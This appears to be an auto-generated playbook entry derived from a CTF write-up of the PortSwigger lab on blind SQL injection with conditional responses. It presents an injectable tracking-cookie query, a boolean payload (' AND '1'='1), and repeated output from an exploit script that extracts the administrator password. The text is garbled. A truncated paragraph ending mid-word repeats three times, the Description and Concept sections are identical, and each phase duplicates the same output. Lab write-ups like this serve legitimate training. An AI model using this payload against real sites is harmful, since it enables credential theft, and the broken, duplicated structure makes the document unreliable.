# Blind SQL injection with conditional responses

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88C4EAF9A0280BA3`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/SQL-Injection/SQLi-11/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-11/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with conditional responses! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with conditional responses! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Blind SQL injection with conditional responses and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python

## Phases

### exploitation: Exploitation

Home page: Tracking cookie: Since this tracking cookie will be supplied to an SQL query, we can assume the SQL statement is: This indeed vulnerable to SQL injection. However, the results from the query are not returned to the user. Let's try to exploit this SQL injection vulnerability! To do so, I'll: Change the tracking cookie value to an SQL injection payload: So the SQL query will become: When we refresh the page, we see Welcome back!: And we change the payload to 1=2: The Welcome back! is mi

Documented artifact:
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'ikI75WAivHT5piK1'

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
False
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
[+] administrator password: <REDACTED_SECRET>

### exploitation: Exploitation (command 2)

Home page: Tracking cookie: Since this tracking cookie will be supplied to an SQL query, we can assume the SQL statement is: This indeed vulnerable to SQL injection. However, the results from the query are not returned to the user. Let's try to exploit this SQL injection vulnerability! To do so, I'll: Change the tracking cookie value to an SQL injection payload: So the SQL query will become: When we refresh the page, we see Welcome back!: And we change the payload to 1=2: The Welcome back! is mi

Documented artifact:
ikI75WAivHT5piK1' AND '1'='1

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
False
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
[+] administrator password: <REDACTED_SECRET>

### exploitation: Exploitation (command 3)

Home page: Tracking cookie: Since this tracking cookie will be supplied to an SQL query, we can assume the SQL statement is: This indeed vulnerable to SQL injection. However, the results from the query are not returned to the user. Let's try to exploit this SQL injection vulnerability! To do so, I'll: Change the tracking cookie value to an SQL injection payload: So the SQL query will become: When we refresh the page, we see Welcome back!: And we change the payload to 1=2: The Welcome back! is mi

Documented artifact:
SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'ikI75WAivHT5piK1' AND '1'='1'

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
True
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
False
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-11]
└─# python3 exploit.py
[+] administrator password: <REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/SQL-Injection/SQLi-11/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-11/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
